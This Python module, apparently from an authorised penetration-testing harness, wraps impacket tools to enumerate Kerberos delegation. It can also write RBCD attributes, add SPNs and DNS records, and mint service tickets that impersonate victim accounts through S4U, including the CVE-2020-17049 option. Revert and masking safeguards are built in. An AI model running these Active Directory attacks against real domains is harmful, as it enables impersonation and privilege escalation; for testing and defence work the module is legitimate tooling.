"""Typed wrappers around impacket's Kerberos-delegation example suite.

Kerberos delegation abuse (The Hacker Recipes `ad/movement/kerberos/delegations/*`). Three installed
impacket examples, one operation each kind:

  findDelegation.py  enumerate every delegation relationship in the domain (unconstrained /
                     constrained [w/ or w/o protocol transition] / RBCD). A normal authenticated
                     LDAP read -> ActionClass.auth_traverse.
  rbcd.py            (re)set msDS-AllowedToActOnBehalfOfOtherIdentity on a victim so an attacker
                     account can S4U2Proxy to it: an AD WRITE. By default paired in the same run
                     with its exact inverse (`-action remove` of the same SID, NOT `flush`, so
                     pre-existing legitimate delegations are untouched) -> intrusive, records a
                     ChangeRecord. With keep=True the write is left in place (a ChangeRecord that
                     says so); operation rbcd_remove takes it off in a run of its own.
  getST.py           request a service ticket; with -impersonate it runs S4U2self(+S4U2proxy) to
                     mint a ticket AS a victim (constrained delegation / RBCD exploitation), or
                     -self for S4U2self-only. The output is a ccache = KEY MATERIAL -> intrusive.

OPERATIONS (the allowlist; the caller picks one, never arbitrary flags):
  enum          findDelegation (whole-domain, or -user <account>)            read
  unconstrained findDelegation (detection only: impacket has no unconstrained-abuse primitive --
                harvesting a coerced TGT needs krbrelayx/printerbug, out of this module's scope --
                so this runs the delegation read and the harness flags the hosts for a coerce step) read
  rbcd          rbcd.py -action write  (+ build_rbcd_revert_argv -> -action remove)                WRITE
  constrained   getST.py -spn <svc> -impersonate <victim> [-altservice ...] [-additional-ticket ..] ticket
  s4u2self      getST.py -spn <svc> -impersonate <victim> -self [-force-forwardable]                ticket

HYGIENE. getST writes a ccache (a usable ticket) to its working directory; that file is KEY
MATERIAL. This module never embeds it: parse_getst returns only the ccache PATH (from getST's own
"Saving ticket in <f>.ccache" line) for the runner to shred or move into the depot, plus metadata
(impersonated principal, SPN, success). The login secret (password / hash / aesKey) is revealed from
the depot at run time, embedded only in the argv the runner execs (no shell), and starred in every
masked/logged command. Like the other tool modules this is DATA: the Request model is the allowlist,
every flag a field, build_argv the single place an argument vector is formed.

INTERFACES VERIFIED against Impacket v0.13.1 (`getST.py|rbcd.py|findDelegation.py --help` + the
example sources in the runner image). impacket's example logger writes to STDOUT
(`logging.StreamHandler(sys.stdout)` in impacket.examples.logger.init), INFO lines prefixed `[*] `,
so every log line below is captured on the runner's stdout.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; never the secret, never $-names
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
# an sAMAccountName (may be a machine account, trailing $) or a user@realm UPN. No spaces/control.
_SAM = re.compile(r"^[A-Za-z0-9._-]{1,256}\$?$")
_UPN = re.compile(r"^[A-Za-z0-9._-]{1,256}\$?(@[A-Za-z0-9_.-]{1,253})?$")
# a Kerberos SPN: class/host[:port][/anything]. host part may carry a realm/instance after a slash.
_SPN = re.compile(r"^[A-Za-z0-9_.-]{1,64}/[A-Za-z0-9_.:@-]{1,255}(/[A-Za-z0-9_.:@-]{1,255})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_CCACHE_PATH = re.compile(r"^[A-Za-z0-9_./@$-]{1,512}\.ccache$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"

MAX_ROWS = 10000  # a delegation enumeration table is small; still bounded


class Operation(str, Enum):
    enum = "enum"                    # findDelegation: list delegation relationships (read)
    unconstrained = "unconstrained"  # findDelegation: detection-only (abuse is out of module scope)
    rbcd = "rbcd"                    # rbcd.py: write msDS-AllowedToActOnBehalfOfOtherIdentity (AD-write)
    rbcd_remove = "rbcd_remove"      # rbcd.py: -action remove, our delegate_from only (closes a kept write)
    addspn = "addspn"                # addspn.py: add an SPN to an account (AD write; revert -r)
    dnstool = "dnstool"              # dnstool.py: add an AD-integrated A record (AD write; revert remove)
    constrained = "constrained"      # getST -spn -impersonate: S4U2self+S4U2proxy as a victim (ticket)
    s4u2self = "s4u2self"            # getST -spn -impersonate -self: S4U2self only (ticket)
    request = "request"              # getST -spn -k -no-pass: a service ticket asked with a HELD ticket


_READ_OPS = (Operation.enum, Operation.unconstrained)      # findDelegation, auth_traverse
_TICKET_OPS = (Operation.constrained, Operation.s4u2self)  # getST with S4U, intrusive
_GETST_OPS = (Operation.constrained, Operation.s4u2self, Operation.request)  # every getST run
# writes that leave directory state: recorded with a revert hint, and reverted unless kept
_WRITE_OPS = (Operation.rbcd, Operation.addspn, Operation.dnstool)
# which op needs which binary: used by the runner to pick the example script.
BINARY = {
    Operation.enum: "findDelegation.py",
    Operation.unconstrained: "findDelegation.py",
    Operation.rbcd: "rbcd.py",
    Operation.rbcd_remove: "rbcd.py",
    Operation.addspn: "addspn.py",
    Operation.dnstool: "dnstool.py",
    Operation.constrained: "getST.py",
    Operation.s4u2self: "getST.py",
    Operation.request: "getST.py",
}


class DelegationRequest(BaseModel):
    """A runnable delegation operation: the operation, the DC, the login (exactly one secret), and
    the per-operation parameters. One login drives the whole op. Secrets it yields (a ccache) and
    the attribute it writes (RBCD) never ride this model -- the parsers return paths/metadata only."""

    model_config = ConfigDict(extra="forbid")

    operation: Operation
    domain: str
    username: str
    dc_ip: str                 # -dc-ip: the DC/KDC address; the plan's policy target
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False   # authenticate from KRB5CCNAME (getST/rbcd/findDelegation -k -no-pass)
    ccache_b64: str | None = None   # the ticket the engine revealed (with use_ccache)

    @field_validator("ccache_b64")
    @classmethod
    def _ccache(cls, value: str | None) -> str | None:
        if value is None:
            return None
        import base64
        try:
            raw = base64.b64decode(value, validate=True)
        except (ValueError, TypeError):
            raise ValueError("ccache_b64: a Kerberos credential cache, base64")
        if not raw.startswith(b"\x05\x04"):
            raise ValueError("ccache_b64: not a Kerberos credential cache (it does not begin with 05 04)")
        return value

    # enum / unconstrained
    target_user: str | None = None   # findDelegation -user: restrict to one account
    include_disabled: bool = False   # findDelegation -disabled

    # rbcd (write): the attacker account we add, and the victim whose attribute we edit.
    # keep=True leaves the write in place so a service ticket can be requested next (operation
    # constrained, logged in as delegate_from); operation rbcd_remove then takes it back off.
    keep: bool = False
    delegate_from: str | None = None  # -delegate-from: attacker-controlled account (often a computer $)
    delegate_to: str | None = None    # -delegate-to: victim object whose RBCD attribute is written

    # addspn / dnstool (AD writes): the record they add, and the account the SPN goes on
    record_fqdn: str | None = None   # dnstool -r: the A record's FQDN
    record_ip: str | None = None     # dnstool -d: the address it points at

    # constrained / s4u2self (getST): the victim to impersonate and the service ticket target
    impersonate: str | None = None    # -impersonate: the victim identity to mint a ticket AS
    spn: str | None = None            # -spn: target service (service/host)
    altservice: str | None = None     # -altservice: rewrite the sname (constrained "any service" trick)
    additional_ticket: str | None = None  # -additional-ticket: a forwardable ST for RBCD+KCD S4U2proxy
    force_forwardable: bool = False   # -force-forwardable: CVE-2020-17049 (s4u2self)

    # -- validators ------------------------------------------------------------------------------

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username", "delegate_from", "delegate_to", "target_user")
    @classmethod
    def _sam(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _SAM.match(value):
            raise ValueError("account must be a single sAMAccountName (trailing $ for a computer), no spaces")
        return value

    @field_validator("impersonate")
    @classmethod
    def _impersonate(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _UPN.match(value):
            raise ValueError("impersonate must be a sAMAccountName or user@realm, no spaces")
        return value

    @field_validator("spn", "altservice")
    @classmethod
    def _spn(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SPN.match(value):
            raise ValueError("spn must be service/host[:port][/realm], e.g. cifs/dc01.corp.example")
        return value

    @field_validator("additional_ticket")
    @classmethod
    def _additional_ticket(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _CCACHE_PATH.match(value) or _CONTROL.search(value):
            raise ValueError("additional_ticket must be a .ccache path")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("dc_ip: an IP address or a hostname")
        return value

    @field_validator("record_fqdn")
    @classmethod
    def _record(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or value.replace(".", "").isdigit():
            raise ValueError("record_fqdn: a DNS name (the A record's owner), not an address")
        return value

    @field_validator("record_ip")
    @classmethod
    def _record_ip(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        try:
            return str(ipaddress.ip_address(value))
        except ValueError:
            raise ValueError("record_ip: the IPv4 address the record points at") from None

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> DelegationRequest:
        # exactly one login secret, or an explicit ccache login (-k -no-pass)
        secrets = sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None])
        if self.use_ccache:
            if secrets:
                raise ValueError("use_ccache authenticates from KRB5CCNAME; give no password/hash/aesKey")
        elif secrets != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key (or use_ccache)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.use_ccache != (self.ccache_b64 is not None):
            raise ValueError("use_ccache and ccache_b64 go together: the ticket is the login")

        # per-operation required parameters (the allowlist's shape)
        if self.operation in (Operation.rbcd, Operation.rbcd_remove):
            if not self.delegate_from or not self.delegate_to:
                raise ValueError(f"{self.operation.value} needs delegate_from (attacker) and delegate_to (victim)")
        elif self.operation is Operation.addspn:
            if not self.delegate_to or not self.spn:
                raise ValueError("addspn needs delegate_to (the account) and spn (what to add)")
            if self.aes_key is not None or self.use_ccache:
                raise ValueError("addspn takes a password or an NT hash, not an AES key or a ticket")
            if self.record_fqdn or self.record_ip:
                raise ValueError("record_fqdn and record_ip are the dnstool operation's")
        elif self.operation is Operation.dnstool:
            if not self.record_fqdn or not self.record_ip:
                raise ValueError("dnstool needs record_fqdn and record_ip")
            if self.delegate_to or self.spn:
                raise ValueError("dnstool adds a DNS record: delegate_to and spn are addspn's")
            if self.use_ccache:
                raise ValueError("dnstool takes a password, NT hash or AES key")
        elif self.operation in _TICKET_OPS:
            if not self.impersonate:
                raise ValueError(f"{self.operation.value} needs impersonate (the victim to mint a ticket as)")
            if not self.spn:
                # -spn is ignored for s4u2self-only but getST still wants a target service string;
                # for constrained it is mandatory.
                raise ValueError(f"{self.operation.value} needs spn (service/host)")
        elif self.operation is Operation.request:
            if not self.spn:
                raise ValueError("request needs spn (the service to ask a ticket for)")
            if not self.use_ccache:
                raise ValueError("request logs in with a Kerberos ticket the depot holds (a ticket item as credential_id)")
            if self.impersonate:
                raise ValueError("request asks a ticket for the login itself: no impersonate")
            if self.additional_ticket or self.force_forwardable:
                raise ValueError("additional_ticket and force_forwardable are for S4U: not with request")
        # altservice/additional_ticket/force_forwardable only make sense for the getST ops
        if self.operation not in _GETST_OPS and (self.altservice or self.additional_ticket
                                                  or self.force_forwardable):
            raise ValueError("altservice/additional_ticket/force_forwardable only apply to getST ops")
        if self.keep and self.operation not in _WRITE_OPS:
            raise ValueError("keep only applies to the writing operations (rbcd, addspn, dnstool)")
        return self

    def action_class(self) -> ActionClass:
        return ActionClass.auth_traverse if self.operation in _READ_OPS else ActionClass.intrusive

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def identity(self, *, mask: bool = False) -> str:
        """impacket's `[domain/]username[:password]` positional. getST has NO password flag, so a
        password login is carried HERE; mask stars it. Hash/aesKey/ccache logins leave it bare."""
        base = f"{self.domain}/{self.username}"
        if self.password is not None:
            return f"{base}:{_STARS if mask else self.password}"
        return base


class DelegationSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names a depot item
    (credential_id); the engine reveals the login at run time and calls to_request(). dc_ip is the
    policy target (scope + egress check it). A ccache the op produces becomes its own depot item via
    the runner, not this spec."""

    model_config = ConfigDict(extra="forbid")

    operation: Operation
    domain: str
    username: str
    dc_ip: str
    credential_id: str
    use_ccache: bool = False
    target_user: str | None = None
    include_disabled: bool = False
    delegate_from: str | None = None
    delegate_to: str | None = None
    keep: bool = False
    impersonate: str | None = None
    spn: str | None = None
    record_fqdn: str | None = None
    record_ip: str | None = None
    altservice: str | None = None
    additional_ticket: str | None = None
    force_forwardable: bool = False

    _domain = field_validator("domain")(DelegationRequest._domain.__func__)
    _sam = field_validator("username", "delegate_from", "delegate_to", "target_user")(DelegationRequest._sam.__func__)
    _impersonate = field_validator("impersonate")(DelegationRequest._impersonate.__func__)
    _spn = field_validator("spn", "altservice")(DelegationRequest._spn.__func__)
    _additional_ticket = field_validator("additional_ticket")(DelegationRequest._additional_ticket.__func__)
    _dc_ip = field_validator("dc_ip")(DelegationRequest._dc_ip.__func__)
    _record = field_validator("record_fqdn")(DelegationRequest._record.__func__)
    _record_ip = field_validator("record_ip")(DelegationRequest._record_ip.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ActionClass.auth_traverse if self.operation in _READ_OPS else ActionClass.intrusive

    def to_request(self, **secret) -> DelegationRequest:
        # a revealed ticket is the login: it decides use_ccache, whatever the spec says
        auth = {**secret, "use_ccache": "ccache_b64" in secret}
        return DelegationRequest(
            operation=self.operation, domain=self.domain, username=self.username, dc_ip=self.dc_ip,
            use_ccache=auth.pop("use_ccache"), target_user=self.target_user,
            include_disabled=self.include_disabled, delegate_from=self.delegate_from,
            delegate_to=self.delegate_to, keep=self.keep, impersonate=self.impersonate, spn=self.spn,
            record_fqdn=self.record_fqdn, record_ip=self.record_ip,
            altservice=self.altservice, additional_ticket=self.additional_ticket,
            force_forwardable=self.force_forwardable, **auth,
        )


def _auth_argv(req: DelegationRequest, *, mask: bool) -> list[str]:
    """The authentication flags common to all three examples. A password login rides the identity
    positional (handled by caller); here we add the non-password secrets and the ccache case."""
    argv: list[str] = []
    if req.nt_hash is not None:
        argv += ["-hashes", _STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aesKey", _STARS if mask else req.aes_key]
    elif req.use_ccache:
        argv += ["-k", "-no-pass"]
    argv += ["-dc-ip", req.dc_ip]
    return argv


def _guard(argv: list[str], *, exempt: set[str]) -> list[str]:
    """Refuse any structural argument that is not plain. The secret (and any masked star) and the
    validated free-form names (SPNs, machine `$` accounts, the identity positional) are exempt: they
    are validated by their own field validators and the runner execs with no shell."""
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_argv(req: DelegationRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for the operation's impacket example (the script name itself is
    BINARY[op]; the runner prepends the interpreter + path). For rbcd this is the WRITE; the revert
    is build_rbcd_revert_argv. mask=True stars the login secret."""
    identity = req.identity(mask=mask)
    # things that are allowed to contain characters outside _SAFE_ARG, or ARE the secret:
    exempt: set[str] = {identity, _STARS, req._hashes() if req.nt_hash else None}  # type: ignore[arg-type]
    for name in (req.username, req.delegate_from, req.delegate_to, req.target_user, req.impersonate):
        if name:
            exempt.add(name)
    exempt.discard(None)  # type: ignore[arg-type]

    if req.operation in _READ_OPS:
        # findDelegation.py  target[/user[:pw]]  [-user U] [-disabled]  <auth>
        argv = [identity]
        if req.target_user:
            argv += ["-user", req.target_user]
        if req.include_disabled:
            argv += ["-disabled"]
        argv += _auth_argv(req, mask=mask)
        return _guard(argv, exempt=exempt)

    if req.operation == Operation.rbcd_remove:
        return build_rbcd_revert_argv(req, mask=mask)

    if req.operation == Operation.rbcd:
        # rbcd.py  identity  -delegate-to V  -delegate-from A  -action write  <auth>
        argv = [identity, "-delegate-to", req.delegate_to, "-delegate-from", req.delegate_from,
                "-action", "write"]
        argv += _auth_argv(req, mask=mask)
        return _guard(argv, exempt=exempt)

    if req.operation is Operation.addspn:
        return _addspn_argv(req, mask=mask)

    if req.operation is Operation.dnstool:
        return _dnstool_argv(req, mask=mask)

    if req.operation is Operation.request:
        # getST.py  identity  -spn S  [-altservice X]  -k -no-pass -dc-ip D: a service ticket for
        # the login itself, asked with the ticket the runner placed (no S4U, nothing impersonated)
        argv = [identity, "-spn", req.spn]
        if req.altservice:
            argv += ["-altservice", req.altservice]
        argv += _auth_argv(req, mask=mask)
        return _guard(argv, exempt=exempt | {req.spn})

    # getST.py  identity  -spn S  -impersonate V  [-altservice X] [-additional-ticket T]
    #           [-self] [-force-forwardable]  <auth>
    argv = [identity, "-spn", req.spn, "-impersonate", req.impersonate]
    if req.altservice:
        argv += ["-altservice", req.altservice]
    if req.additional_ticket:
        argv += ["-additional-ticket", req.additional_ticket]
    if req.operation == Operation.s4u2self:
        argv += ["-self"]
        if req.force_forwardable:
            argv += ["-force-forwardable"]
    argv += _auth_argv(req, mask=mask)
    return _guard(argv, exempt=exempt)


def build_rbcd_revert_argv(req: DelegationRequest, *, mask: bool = False) -> list[str]:
    """The exact inverse of the rbcd WRITE: remove ONLY our delegate_from SID from the victim's
    attribute (`-action remove`, not `-action flush` which would wipe every entry including any
    legitimate pre-existing delegation). Run by the runner in the same job to close the window, and
    the command a ChangeRecord carries as its revert hint."""
    if req.operation not in (Operation.rbcd, Operation.rbcd_remove):
        raise ValueError("build_rbcd_revert_argv is only for the rbcd operations")
    identity = req.identity(mask=mask)
    exempt = {identity, _STARS, req._hashes() if req.nt_hash else None, req.username,  # type: ignore[arg-type]
              req.delegate_from, req.delegate_to}
    exempt.discard(None)  # type: ignore[arg-type]
    argv = [identity, "-delegate-to", req.delegate_to, "-delegate-from", req.delegate_from,
            "-action", "remove"]
    argv += _auth_argv(req, mask=mask)
    return _guard(argv, exempt=exempt)


def render_command(req: DelegationRequest) -> str:
    """The masked command line (example name + argv) for the operator to run by hand."""
    return " ".join([BINARY[req.operation], *build_argv(req, mask=True)])


def _addspn_argv(req: DelegationRequest, *, mask: bool = False, remove: bool = False) -> list[str]:
    """addspn.py: -u DOMAIN\\user, -p <password|LM:NT>, -t <account>, -s <spn> ([ -r ]), <DC>.
    (AES keys and tickets are not addspn logins; the request model refuses them.)"""
    identity = f"{req.domain}\\{req.username}"
    secret = _STARS if mask else (req.password if req.password is not None else req._hashes())
    argv = ["addspn.py", "-u", identity, "-p", secret, "-t", req.delegate_to, "-s", req.spn]
    if remove:
        argv.append("-r")
    argv.append(req.dc_ip)
    exempt = {identity, secret, _STARS, req.delegate_to, req.spn, req._hashes() if req.nt_hash else None}
    exempt.discard(None)  # type: ignore[arg-type]
    return _guard(argv, exempt=exempt)


def _dnstool_argv(req: DelegationRequest, *, mask: bool = False, remove: bool = False) -> list[str]:
    """dnstool.py: -u DOMAIN\\user, -p <password|LM:NT> or -aesKey, -r <fqdn>, -a add|ldapdelete,
    -d <ip>, <DC>. The revert of an added record is ldapdelete of that record (`remove` only marks
    it for cleanup and leaves it in the zone)."""
    identity = f"{req.domain}\\{req.username}"
    if req.aes_key is not None:
        login = ["-aesKey", _STARS if mask else req.aes_key]
    else:
        secret = _STARS if mask else (req.password if req.password is not None else req._hashes())
        login = ["-p", secret]
    argv = ["dnstool.py", "-u", identity, *login, "-r", req.record_fqdn,
            "-a", "ldapdelete" if remove else "add", "-d", req.record_ip, req.dc_ip]
    exempt = {identity, req.record_fqdn, req.record_ip, req.dc_ip, _STARS,
              req.password, req.aes_key, req._hashes() if req.nt_hash else None}
    exempt.discard(None)  # type: ignore[arg-type]
    return _guard(argv, exempt=exempt)


def build_write_revert_argv(req: DelegationRequest, *, mask: bool = False) -> list[str]:
    """The inverse of one of the writing operations: rbcd's remove, addspn -r, dnstool ldapdelete."""
    if req.operation is Operation.rbcd:
        return build_rbcd_revert_argv(req, mask=mask)
    if req.operation is Operation.addspn:
        return _addspn_argv(req, mask=mask, remove=True)
    if req.operation is Operation.dnstool:
        return _dnstool_argv(req, mask=mask, remove=True)
    raise ValueError("build_write_revert_argv is only for rbcd, addspn and dnstool")


def write_change_record(req: DelegationRequest) -> dict:
    """The ChangeRecord metadata for a writing operation, plus its masked revert command."""
    if req.operation not in _WRITE_OPS:
        raise ValueError("write_change_record is only for rbcd, addspn and dnstool")
    kind, obj, value = {
        Operation.rbcd: ("rbcd", req.delegate_to, req.delegate_from),
        Operation.addspn: ("spn", req.delegate_to, req.spn),
        Operation.dnstool: ("dns", req.record_fqdn, req.record_ip),
    }[req.operation]
    return {
        "kind": kind,
        "object": obj,
        "value": value,
        "revert_hint": " ".join([BINARY[req.operation], *build_write_revert_argv(req, mask=True)]),
    }


def rbcd_change_record(req: DelegationRequest) -> dict:
    """The fields for a relay_models.ChangeRecord describing the rbcd WRITE: metadata only (who was
    granted delegation to whom) plus the masked remove command as the revert hint. The runner builds
    the ChangeRecord from this and flips `reverted` when build_rbcd_revert_argv succeeds."""
    if req.operation not in (Operation.rbcd, Operation.rbcd_remove):
        raise ValueError("rbcd_change_record is only for the rbcd operations")
    return {
        "kind": "rbcd",
        "object": req.delegate_to,     # the victim whose attribute we wrote
        "value": req.delegate_from,    # the attacker account we granted (metadata, not a secret)
        "revert_hint": " ".join([BINARY[req.operation], *build_rbcd_revert_argv(req, mask=True)]),
    }


# -- parsers -------------------------------------------------------------------------------------
# All match impacket's example output on STDOUT (logger StreamHandler(sys.stdout); INFO -> "[*] ").

_INFO = r"(?:\[\*\]\s*)?"  # tolerate the impacket "[*] " INFO bullet (and its absence)

# getST: 172  "Saving ticket in %s" % (saveFileName + '.ccache')
_GETST_CCACHE = re.compile(_INFO + r"Saving ticket in (?P<path>\S+\.ccache)")
# getST: 817  "Impersonating %s" % impersonate
_GETST_IMP = re.compile(_INFO + r"Impersonating (?P<who>\S+)")
# getST S4U failure hints (818-831): the KDC errors surfaced on a failed constrained/RBCD mint
_GETST_FAIL = re.compile(r"KDC_ERR_(?:S_PRINCIPAL_UNKNOWN|BADOPTION|TGT_REVOKED|POLICY|C_PRINCIPAL_UNKNOWN)")
# a transport failure reaching the KDC (printed WITHOUT a bullet, e.g. "[Errno Connection error
# (10.0.0.1:88)] [Errno 113] No route to host") -- verified live against an unreachable DC.
_GETST_CONN = re.compile(r"(?:Connection error|No route to host|Connection refused|timed out|Errno \d+\])")
# benign getST line emitted when NOT using -k; must not be mistaken for the failure reason.
_BENIGN = "CCache file is not found"
# rbcd: 126/170  "Delegation rights modified successfully!"  (write AND remove)
_RBCD_OK = re.compile(_INFO + r"Delegation rights modified successfully!")
# rbcd: 127  "%s can now impersonate users on %s via S4U2Proxy" (write only -- distinguishes from remove)
_RBCD_WROTE = re.compile(_INFO + r"(?P<frm>\S+) can now impersonate users on (?P<to>\S+) via S4U2Proxy")
# rbcd: 138  "%s can already impersonate users on %s via S4U2Proxy" (idempotent write: already present)
_RBCD_ALREADY = re.compile(_INFO + r"(?P<frm>\S+) can already impersonate users on (?P<to>\S+) via S4U2Proxy")
# rbcd read: 234  "    %-10s   (%s)" % (SamAccountName, SID)
_RBCD_ENTRY = re.compile(r"^\s*" + _INFO + r"\s*(?P<sam>\S+)\s+\((?P<sid>S-[0-9-]+)\)\s*$")
# a generic impacket error line (logger ERROR -> "[-] ")
_ERR = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$")


def parse_getst(stdout: str) -> dict:
    """What getST produced. ccache_path is the saved ticket (KEY MATERIAL): returned as a PATH only,
    for the runner to shred or move into the depot -- never read/embedded here. impersonated is the
    victim the ticket maps to. success is the "Saving ticket" line (getST only writes the ccache on a
    completed S4U chain). On failure, the KDC error (if any) is surfaced as `error`."""
    out: dict = {"success": False, "ccache_path": None, "impersonated": None, "error": None}
    m = _GETST_IMP.search(stdout)
    if m:
        out["impersonated"] = m.group("who")
    m = _GETST_CCACHE.search(stdout)
    if m:
        out["ccache_path"] = m.group("path")
        out["success"] = True
    if not out["success"]:
        fail = _GETST_FAIL.search(stdout)
        # the whole transport-failure line (printed without a bullet), if any
        conn = next((l.strip() for l in stdout.splitlines() if _GETST_CONN.search(l)), None)
        # the first non-benign "[-]" error line, if any
        bullet = next((e.group("msg") for e in (_ERR.match(l.strip()) for l in stdout.splitlines())
                       if e and _BENIGN not in e.group("msg")), None)
        out["error"] = fail.group(0) if fail else (conn or bullet)
    return out


def parse_rbcd_write(stdout: str) -> dict:
    """Outcome of an rbcd WRITE. wrote=True when the attribute was modified this run; already=True
    when our SID was present already (also a usable state -- the delegation exists). Both mean the
    victim now trusts delegate_from, so the runner opens a ChangeRecord either way. On an LDAP error
    (insufficient rights / constraint violation) wrote/already are False and `error` carries it."""
    out: dict = {"wrote": False, "already": False, "delegate_from": None, "delegate_to": None, "error": None}
    m = _RBCD_WROTE.search(stdout)
    if m and _RBCD_OK.search(stdout):
        out["wrote"] = True
        out["delegate_from"], out["delegate_to"] = m.group("frm"), m.group("to")
        return out
    m = _RBCD_ALREADY.search(stdout)
    if m:
        out["already"] = True
        out["delegate_from"], out["delegate_to"] = m.group("frm"), m.group("to")
        return out
    err = _ERR.search(stdout)
    if err:
        out["error"] = err.group("msg")
    return out


def parse_rbcd_revert(stdout: str) -> dict:
    """Outcome of the rbcd `-action remove` revert. reverted=True on the "modified successfully"
    line (remove emits the same line as write but without "can now impersonate")."""
    out: dict = {"reverted": False, "error": None}
    if _RBCD_OK.search(stdout):
        out["reverted"] = True
    else:
        err = _ERR.search(stdout)
        if err:
            out["error"] = err.group("msg")
    return out


def parse_write(stdout: str) -> dict:
    """addspn/dnstool outcome: {error}. Both exit non-zero on failure; this surfaces the first
    "[-]" line for the record, and the runner keeps the exit code as the primary verdict."""
    err = _ERR.search(stdout)
    return {"error": err.group("msg") if err else None}


def parse_find(stdout: str) -> list[dict]:
    """findDelegation's table -> one dict per account. The table is printed to stdout with a header
    `AccountName AccountType DelegationType DelegationRightsTo SPN Exists` and a dashed rule; rows
    follow until a blank line. Whitespace-split on >=2 spaces so multi-word DelegationType
    ('Constrained w/ Protocol Transition') and rights stay intact. Metadata only; no secrets here."""
    out: list[dict] = []
    in_table = False
    for raw in stdout.splitlines():
        line = raw.rstrip()
        low = line.strip().lower()
        if low.startswith("accountname") and "delegationtype" in low:
            in_table = True
            continue
        if not in_table:
            continue
        if not line.strip() or set(line.strip()) <= {"-", " "}:
            # the dashed rule under the header, or the blank line that ends the table
            if out:
                break
            continue
        cols = re.split(r"\s{2,}", line.strip())
        if len(cols) < 3:
            continue
        out.append({
            "account": cols[0],
            "account_type": cols[1] if len(cols) > 1 else "",
            "delegation_type": cols[2] if len(cols) > 2 else "",
            "rights_to": cols[3] if len(cols) > 3 else "",
            "spn_exists": cols[4] if len(cols) > 4 else "",
        })
        if len(out) >= MAX_ROWS:
            break
    return out
